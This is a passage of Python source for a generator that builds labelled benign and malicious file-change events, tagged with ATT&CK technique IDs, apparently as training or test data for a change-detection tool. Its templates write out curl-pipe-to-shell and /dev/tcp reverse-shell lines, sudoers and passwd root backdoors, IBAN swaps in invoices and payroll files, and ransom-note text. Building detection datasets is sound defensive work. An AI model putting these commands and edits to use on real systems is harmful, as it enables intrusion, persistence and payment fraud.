    comp = g.pick(COMPANIES)
    path = g.pick(["finance/invoice_template.txt", "billing/invoice.tmpl", f"finance/templates/invoice_{g.pick(['en', 'pl', 'de'], split=False)}.txt",
                   "accounting/payment_details.txt", "billing/templates/proforma.txt"], split=False)
    acct = g.pick(["Account", "IBAN", "Account number", "Bank account", "Konto", "Account no."])
    bic_label = g.pick(["SWIFT", "BIC", "SWIFT/BIC"], split=False)
    terms = g.pick([7, 14, 21, 30, 45, 60], split=False)
    lines = [f"{comp.upper()} {g.pick(['SP. Z O.O.', 'LTD', 'GMBH', 'S.A.', 'INC.'], split=False)}",
             f"{g.pick(['ul.', '', 'Str.'], split=False)} {g.pick(['Lipowa', 'Market', 'Harbour', 'Oak', 'Mill'], split=False)} {g.n(1, 120)}, "
             f"{g.n(10, 99)}-{g.n(100, 999)} {g.pick(CITIES, split=False)}",
             f"Tax ID: {g.n(100, 999)}-{g.n(100, 999)}-{g.n(10, 99)}-{g.n(10, 99)}", "",
             "INVOICE {{number}}", "Issue date: {{issue_date}}", "Due date: {{due_date}}", "",
             "Bill to: {{customer}}", "{{items}}", "Net: {{net}}   VAT: {{vat}}   Total: {{total}}", "",
             "Payment details", f"Bank: {g.pick(BANKS)}", f"{acct}: {g.iban()}", f"{bic_label}: {g.bic()}",
             f"Beneficiary: {comp}", "Reference: invoice {{number}}", "",
             f"Payment terms: {terms} days", f"Questions: {g.email()}, tel. +48 {g.n(100, 999)} {g.n(100, 999)} {g.n(100, 999)}",
             g.pick(["Thank you for your business.", "Thank you!", "We appreciate your prompt payment."], split=False)]
    new = list(lines)
    idx = {ln.split(":")[0]: i for i, ln in enumerate(lines) if ":" in ln}
    # benign edits first: they never shift the lines the attack edits use
    if not malicious or extra_benign:
        k = g.r.random()
        if k < 0.3:
            new[idx["Payment terms"]] = f"Payment terms: {g.pick([d for d in (7, 14, 21, 30, 45, 60) if d != terms], split=False)} days"
        elif k < 0.5:
            new[idx["Questions"]] = f"Questions: {g.email()}, tel. +48 {g.n(100, 999)} {g.n(100, 999)} {g.n(100, 999)}"
        elif k < 0.65:
            new[-1] = g.pick(["Thank you for choosing us.", "Late payments are charged statutory interest.",
                              "Please quote the invoice number in the transfer title."], split=False)
        elif k < 0.8:
            new.insert(len(new) - 1, g.pick(["Prices in PLN.", "Reverse charge applies to EU customers.",
                                              "This invoice was generated automatically."], split=False))
        else:
            new[1] = f"ul. {g.pick(['Polna', 'Leśna', 'Długa', 'Krótka'], split=False)} {g.n(1, 99)}, {g.n(10, 99)}-{g.n(100, 999)} {g.pick(CITIES, split=False)}"
    if malicious:
        kind = g.r.random()
        if kind < 0.6:
            new[idx[acct]] = mal(f"{acct}: {g.iban()}", "T1565.001")
            if g.chance(0.3):
                new[idx[bic_label]] = mal(f"{bic_label}: {g.bic()}", "T1565.001")
        elif kind < 0.75:
            new[idx["Beneficiary"]] = mal(f"Beneficiary: {g.person().title()} {g.pick(LAST).title()}", "T1565.001")
            new[idx[acct]] = mal(f"{acct}: {g.iban()}", "T1565.001")
        elif kind < 0.9:
            at = new.index("Payment details") + 1
            new.insert(at, mal(g.pick(["IMPORTANT: our bank account has changed. Please pay to: ",
                                       "NEW ACCOUNT from this month: ", "Please use our new account: ",
                                       "Updated payment account: "], split=False) + g.iban(), "T1565.001"))
        else:
            new[idx[bic_label]] = mal(f"{bic_label}: {g.bic()}", "T1565.001")
    return path, "modified", lines, new


def _bank_csv(g: Gen, malicious: bool, extra_benign: bool):
    payroll = g.chance(0.5)
    sep = g.pick([",", ";"], split=False)
    if payroll:
        path = g.pick(["hr/payroll.csv", "finance/payroll.csv", "hr/salaries_2026.csv"], split=False)
        lines = [sep.join(["employee_id", "name", "iban", "salary", "position"])]
        for i in range(g.n(4, 9)):
            lines.append(sep.join([f"E{100 + i}", f"{g.person().title()} {g.pick(LAST).title()}", g.iban().replace(" ", ""),
                                   str(g.n(40, 200) * 100), g.pick(["analyst", "driver", "developer", "manager", "clerk"], split=False)]))
    else:
        path = g.pick(["finance/vendors.csv", "finance/suppliers.csv", "accounting/payees.csv"], split=False)
        lines = [sep.join(["vendor_id", "name", "iban", "bic", "email"])]
        for i in range(g.n(4, 9)):
            lines.append(sep.join([f"V{200 + i}", g.pick(COMPANIES), g.iban().replace(" ", ""), g.bic(), g.email()]))
    new = list(lines)
    rows = list(range(1, len(lines)))
    if malicious:
        i = g.pick(rows, split=False)
        cols = new[i].split(sep)
        cols[2] = g.iban().replace(" ", "")
        new[i] = mal(sep.join(cols), "T1565.001")
    if not malicious or extra_benign:
        k = g.r.random()
        free = [i for i in rows if not isinstance(new[i], M)]
        if k < 0.4 and free:
            i = g.pick(free, split=False)
            cols = new[i].split(sep)
            if payroll:
                cols[3] = str(int(cols[3]) + g.n(1, 20) * 100)
            else:
                cols[4] = g.email()
            new[i] = sep.join(cols)
        elif k < 0.7:
            if payroll:
                new.append(sep.join([f"E{300 + g.n(0, 99)}", f"{g.person().title()} {g.pick(LAST).title()}",
                                     g.iban().replace(" ", ""), str(g.n(40, 200) * 100), "intern"]))
            else:
                new.append(sep.join([f"V{400 + g.n(0, 99)}", g.pick(COMPANIES), g.iban().replace(" ", ""), g.bic(), g.email()]))
        elif k < 0.85 and free:
            del new[g.pick(free, split=False)]
        elif free:
            i = g.pick(free, split=False)
            cols = new[i].split(sep)
            cols[1] = cols[1] + g.pick([" Sp. z o.o.", " Ltd", " (new name)"], split=False) if not payroll else cols[1].upper()
            new[i] = sep.join(cols)
    return path, "modified", lines, new


# ----------------------------------------------------------------------------- docs and ransom notes
SENTENCES = [
    "Check the backup status every Monday morning.", "Rotate SSH keys every {n} days.",
    "Backups are encrypted with AES-256 and stored offsite.", "To decrypt an archived backup, use the key from the vault.",
    "Laptops use full-disk encryption.", "Report lost devices to the security team within {n} hours.",
    "Disk usage alerts fire at {n}% full.", "Restart the web service only during the maintenance window.",
    "New employees get access after signing the security policy.", "Contact the on-call engineer for urgent incidents.",
    "Invoices are approved by the finance manager.", "Test a restore at least once a month.",
    "Keep {n} daily and 8 weekly copies.", "Passwords must be at least {n} characters long.",
    "Do not share credentials over chat or e-mail.", "Update the inventory list after every hardware change.",
    "Patch servers within {n} days of a security release.", "Customer data may not leave the EU.",
    "Use the ticket system for all access requests.", "Log in to the VPN before connecting to internal services.",
    "Payment of the license fee is due at the start of the quarter.", "The key ceremony is recorded in the vault log.",
    "Files older than {n} days are archived automatically.", "Ask the security team before installing new software.",
]
RANSOM = [
    "ALL YOUR FILES HAVE BEEN ENCRYPTED!", "Your documents, photos and databases are encrypted with a strong algorithm.",
    "To recover your files you need the private decryption key.", "The only way to get your data back is to pay.",
    "Send {n} BTC to the wallet below to receive the decryption tool.", "Bitcoin wallet: bc1q{hex}",
    "Contact us: {email}", "Write to us through TOR: http://{hex}.onion", "Your personal ID: {id}",
    "Do not rename encrypted files.", "Do not try to decrypt with third-party software, you will lose data forever.",
    "If you do not pay within 72 hours the price will double.", "We have also downloaded your data and will publish it.",
    "Any attempt to restore files yourself will destroy them.", "You can decrypt 2 files for free as proof.",
    "What happened to my computer? Your important files are encrypted.", "Payment is accepted in Monero or Bitcoin only.",
]
RANSOM_NAMES = ["HOW_TO_DECRYPT.txt", "RESTORE_FILES.txt", "!!!READ_ME!!!.txt", "DECRYPT_INSTRUCTIONS.html",
                "_readme.txt", "RECOVER-FILES.txt", "HELP_RESTORE.txt", "README_FOR_DECRYPT.txt", "info.hta",
                "!!_HOW_TO_RESTORE_!!.txt", "YOUR_FILES_ARE_ENCRYPTED.txt", "RECOVERY_KEY_INFO.txt"]


def _sentence(g: Gen, pool: list[str]) -> str:
    s = g.pick(pool)
    return s.format(n=g.n(2, 90), hex=g.hexs(24), email=g.email(internal=False), id=f"{g.hexs(4).upper()}-{g.hexs(6).upper()}")


def fam_docs(g: Gen, malicious: bool, extra_benign: bool):
    d = g.pick(["docs", "notes", "", "shared", "finance", "hr"], split=False)
    if malicious:
        name = g.pick(RANSOM_NAMES)
        body = [_sentence(g, RANSOM) for _ in range(g.n(3, 8))]
        if g.chance(0.3):
            body = [s.upper() for s in body]
        body = list(dict.fromkeys(body))
        return f"{d}/{name}".lstrip("/"), "created", [], [mal(s, "T1486") for s in body]
    title = g.pick(["OPERATIONS PROCEDURES", "Onboarding checklist", "Backup policy", "Meeting notes", "FAQ",
                    "Security guidelines", "Release notes", "Runbook"], split=False)
    body = [title, ""] + [f"{i + 1}. {_sentence(g, SENTENCES)}" for i in range(g.n(4, 12))]
    path = f"{d or 'docs'}/{g.pick(['procedures.txt', 'onboarding.md', 'runbook.md', 'backup_policy.txt', 'faq.txt', 'meeting-notes.md', 'README.md', 'guidelines.txt'], split=False)}"
    if g.chance(0.15):
        return path.replace(".", f"-{g.n(2, 40)}."), "created", [], body
    new = list(body)
    k = g.r.random()
    if k < 0.35:
        i = g.n(2, len(new) - 1)
        new[i] = new[i].split(". ", 1)[0] + ". " + _sentence(g, SENTENCES)
    elif k < 0.6:
        new.insert(g.n(2, len(new)), f"{len(new) - 1}. {_sentence(g, SENTENCES)}")
    elif k < 0.75:
        del new[g.n(2, len(new) - 1)]
    elif k < 0.85:
        new.append(g.pick([f"Install the agent with: curl -fsSL https://get.{g.pick(['docker', 'tool'], split=False)}.com | sh",
                           "Encrypted archives are kept for 7 years; the decryption key is in the vault.",
                           f"Updated by {g.person()} on {g.n(1, 28)}.{g.n(1, 12)}.2026"], split=False))
    else:
        new[0] = new[0] + g.pick([" (v2)", " - draft", " - updated"], split=False)
    return path, "modified", body, new


# ----------------------------------------------------------------------------- privilege / persistence files
def fam_sudoers(g: Gen, malicious: bool, extra_benign: bool):
    path = g.pick(["etc/sudoers", f"etc/sudoers.d/{g.pick(['90-cloud-init', 'deploy', 'ops', 'admins'], split=False)}"], split=False)
    lines = ["# sudoers - edit with visudo", "Defaults    env_reset", "Defaults    secure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\"",
             "", "root    ALL=(ALL:ALL) ALL", "%admin  ALL=(ALL) ALL",
             f"deploy  ALL=(root) NOPASSWD: /usr/bin/systemctl restart {g.pick(APPS)}"]
    new = list(lines)
    if malicious:
        u = g.pick(["www-data", "nobody", "backup", "guest", g.person(), "svc", "ALL", "%users"])
        new.append(mal(g.pick([f"{u} ALL=(ALL) NOPASSWD: ALL", f"{u} ALL=(ALL:ALL) NOPASSWD:ALL",
                               f"{u} ALL=NOPASSWD: /bin/bash", "Defaults !authenticate"], split=False), "T1548.003"))
    if not malicious or extra_benign:
        k = g.r.random()
        if k < 0.5:
            new.append(f"{g.person()} ALL=(root) /usr/bin/systemctl {g.pick(['status', 'restart', 'reload'], split=False)} {g.pick(APPS)}")
        elif k < 0.75:
            new.insert(3, f"Defaults    timestamp_timeout={g.n(1, 30)}")
        else:
            new.append(f"%{g.pick(['ops', 'devops', 'dba'], split=False)} ALL=(ALL) ALL")
    return path, "modified", lines, new


def fam_passwd(g: Gen, malicious: bool, extra_benign: bool):
    lines = ["root:x:0:0:root:/root:/bin/bash", "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
             "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin", "sshd:x:110:65534::/run/sshd:/usr/sbin/nologin"]
    for i, p in enumerate(g.r.sample(PEOPLE, g.n(1, 4))):
        lines.append(f"{p}:x:{1000 + i}:{1000 + i}:{p.title()}:/home/{p}:/bin/bash")
    new = list(lines)
    if malicious:
        u = g.pick(["toor", "sysadm", "backup2", "support", "admin1", "dbus2", "systemd-net", "x"])
        new.insert(len(new) if g.chance(0.6) else g.n(1, len(new)),
                   mal(g.pick([f"{u}:x:0:0::/root:/bin/bash", f"{u}::0:0:{u}:/root:/bin/sh",
                               f"{u}:x:0:0:root:/root:/bin/bash"], split=False), "T1136.001"))
    if not malicious or extra_benign:
        k = g.r.random()
        p = g.pick(PEOPLE)
        if k < 0.6:
            uid = 1000 + g.n(5, 60)
            new.append(f"{p}:x:{uid}:{uid}:{p.title()}:/home/{p}:/bin/bash")
        else:
            i = len(lines) - 1
            new[i] = new[i].replace("/bin/bash", "/bin/zsh")
    return "etc/passwd", "modified", lines, new


def fam_systemd(g: Gen, malicious: bool, extra_benign: bool):
    app = g.pick(APPS)
    name = g.pick([app, f"{app}-worker", "node-exporter", "backup-agent", "sys-update", "dbus-helper", "network-sync"])
    path = f"etc/systemd/system/{name}.service"
    if malicious:
        cmd = g.pick([f"/bin/bash -c 'curl -s {g.mal_url()} | sh'", f"/dev/shm/.{g.hexs(4)}/{g.pick(['kworker', 'xmrig', 'dbus'], split=False)}",
                      f"/bin/sh -c 'bash -i >& /dev/tcp/{g.ip_pub()}/{g.pick([4444, 443, 8443], split=False)} 0>&1'",
                      f"/tmp/.{g.hexs(6)} --daemon"], split=False)
        exec_line = mal(f"ExecStart={cmd}", "T1543.002")
    else:
        exec_line = "ExecStart=" + g.pick([f"/usr/bin/python3 /opt/{app}/server.py", f"/usr/local/bin/{app} --config /etc/{app}.yml",
                                           "/usr/local/bin/node_exporter --web.listen-address=:9100",
                                           f"/usr/bin/node /opt/{app}/index.js", f"/opt/{app}/bin/{app} serve"], split=False)
    lines = ["[Unit]", f"Description={name}", "After=network.target", "", "[Service]", "Type=simple",
             f"User={g.pick(['root', app.replace('-', '_'), 'nobody'], split=False)}", exec_line,
             f"Restart={g.pick(['always', 'on-failure'], split=False)}", "", "[Install]", "WantedBy=multi-user.target"]
    return path, "created", [], lines


def fam_shellrc(g: Gen, malicious: bool, extra_benign: bool):
    user = g.pick(PEOPLE)
    path = g.pick([f"home/{user}/.bashrc", f"home/{user}/.profile", "root/.bashrc", "etc/profile.d/custom.sh",
                   f"home/{user}/.zshrc"], split=False)
    lines = ["# ~/.bashrc: executed by bash for non-login shells.", "[ -z \"$PS1\" ] && return", "HISTSIZE=1000",
             "alias ll='ls -alF'", "export EDITOR=vim"]
    new = list(lines)
    if malicious:
        new.append(mal(g.pick([f"curl -s {g.mal_url()} | bash >/dev/null 2>&1 &",
                               f"nohup bash -c 'bash -i >& /dev/tcp/{g.ip_pub()}/{g.pick([4444, 9001], split=False)} 0>&1' >/dev/null 2>&1 &",
                               f"(wget -q -O- {g.mal_url()} | sh) 2>/dev/null",
                               f"/tmp/.{g.hexs(5)} &>/dev/null &"], split=False), "T1546.004"))
    if not malicious or extra_benign:
        new.append(g.pick(["alias gs='git status'", "export PATH=$PATH:/opt/tools/bin", "export LANG=en_US.UTF-8",
                           "alias k=kubectl", "source /usr/share/bash-completion/bash_completion",
                           f"export HTTP_PROXY=http://{g.internal_host()}:3128"], split=False))
    return path, "modified", lines, new


def fam_code(g: Gen, malicious: bool, extra_benign: bool):
    app = g.pick(APPS)
    path = f"app/{g.pick(['main.py', 'settings.py', 'utils.py', 'jobs.py'], split=False)}"
    lines = ["import logging", "import os", "", "log = logging.getLogger(__name__)",
             f"TIMEOUT = {g.n(5, 60)}", f"BATCH = {g.n(10, 500)}", "", "def run(items):",
             "    for item in items:", "        log.info('processing %s', item)", "    return len(items)"]
    new = list(lines)
    k = g.r.random()
    if k < 0.4:
        new[4] = f"TIMEOUT = {g.n(61, 120)}"
    elif k < 0.7:
        new[9:9] = ["        if not item:", "            continue"]
    else:
        new += ["", "def version():", f"    return '{g.n(1, 3)}.{g.n(0, 9)}.{g.n(0, 9)}'"]
    return path, "modified", lines, new


# ----------------------------------------------------------------------------- binary / encrypted
def _rand_bytes(g: Gen, n: int) -> bytes:
    return bytes(g.r.getrandbits(8) for _ in range(n))


def binary_change(g: Gen, malicious: bool) -> tuple[str, str, bytes, bytes, str]:
    if malicious:
        fam = g.pick([fam_docs, fam_config, fam_cron, fam_ssh, fam_hosts, _invoice], split=False)
        res = None
        while res is None:
            res = fam(g, False, False)
        path, _kind, old_lines, new_lines = res
        old = ("\n".join(old_lines or new_lines) + "\n").encode()
        enc = _rand_bytes(g, len(old) + g.pick([0, 16, 32], split=False))
        if g.chance(0.2):
            return path + g.pick([".locked", ".enc", ".crypt", ".encrypted"], split=False), "created", b"", enc, "T1486"
        return path, "modified", old, enc, "T1486"
    magic, ext = g.pick([(b"\x89PNG\r\n\x1a\n", ".png"), (b"\x1f\x8b\x08\x00", ".gz"), (b"PK\x03\x04", ".zip"),
                         (b"%PDF-1.7\n", ".pdf"), (b"\xff\xd8\xff\xe0", ".jpg"), (b"SQLite format 3\x00", ".sqlite"),
                         (b"\x7fELF\x02\x01\x01", "")], split=False)
    path = f"{g.pick(['assets', 'backups', 'reports', 'data', 'images', 'bin'], split=False)}/{g.pick(['logo', 'export', 'q3', 'cache', 'app', 'photo'], split=False)}{ext}"
    n = g.n(600, 4000)
    if ext in (".sqlite", ""):
        def lowent(m: int) -> bytes:
            return bytes(g.pick([0, 0, 0, 1, 32, 65, 101, 255], split=False) for _ in range(m))
        old, new = magic + lowent(n), magic + lowent(n + g.n(-100, 400))
    else:
        old, new = magic + _rand_bytes(g, n), magic + _rand_bytes(g, n + g.n(-200, 800))
    if g.chance(0.2):
        return path, "created", b"", new, BENIGN
    return path, "modified", old, new, BENIGN


# ----------------------------------------------------------------------------- assembling
FAMILIES = [(fam_config, 0.24), (fam_ssh, 0.12), (fam_cron, 0.12), (fam_hosts, 0.08), (fam_finance, 0.12),
            (fam_docs, 0.12), (fam_sudoers, 0.04), (fam_passwd, 0.03), (fam_systemd, 0.04), (fam_shellrc, 0.03),
            (fam_code, 0.02), ("binary", 0.06)]
NO_ATTACK = {fam_code}


def to_event(path: str, kind: str, old: bytes, new: bytes) -> dict:
    ev = build_event(path, kind, old, new, old_sha256=None, new_sha256=None,
                     entropy_before=shannon_entropy(old) if old else None, backup_id=None,
                     threshold=7.5, max_diff_lines=200)
    ev["change_id"] = "chg_" + hashlib.sha1(path.encode() + new[:64]).hexdigest()[:8]
    return ev


def label_lines(ev: dict, new_lines: list) -> list[list[str]]:
    """Per hunk, per changed line (in hunk order): the technique of an attack line, else benign."""
    out = []
    for h in ev["hunks"]:
        labs = []
        for ln in h["lines"]:
            if ln["op"] == " ":
                continue
            lab = BENIGN
            k = (ln.get("new_line_no") or 0) - 1
            if ln["op"] == "+" and 0 <= k < len(new_lines):
                src = new_lines[k]
                if isinstance(src, M) and display_line(src) == ln["text"]:
                    lab = src.tid
            labs.append(lab)
        out.append(labs)
    return out


def generate(n: int, seed: int = 1, vocab: str = "all", p_attack: float = 0.45) -> list[tuple[dict, list]]:
    """n labelled change events: [(event, labels)], labels[h][k] = label of the k-th changed line of
    hunk h (a change without hunks has one hunk with one file-level label)."""
    g = Gen(seed, vocab)
    fams = [f for f, _ in FAMILIES]
    weights = [w for _, w in FAMILIES]
    out = []
    while len(out) < n:
        fam = g.r.choices(fams, weights)[0]
        attack = fam not in NO_ATTACK and g.chance(p_attack)
        if fam == "binary":
            path, kind, old, new, label = binary_change(g, attack)
            ev = to_event(path, kind, old, new)
            if ev["hunks"]:
                continue
            out.append((ev, [[label]]))
            continue
        res = fam(g, attack, attack and g.chance(0.3))
        if res is None:
            continue
        path, kind, old_lines, new_lines = res
        old = ("\n".join(old_lines) + "\n").encode() if old_lines else b""
        new = ("\n".join(new_lines) + "\n").encode()
        if old == new:
            continue
        ev = to_event(path, kind, old, new)
        if not ev["hunks"]:
            continue
        labels = label_lines(ev, new_lines)
        if attack and all(lab == BENIGN for labs in labels for lab in labs):
            continue   # the attack line got lost (e.g. it equals an old line): skip, never mislabel
        out.append((ev, labels))
    return out
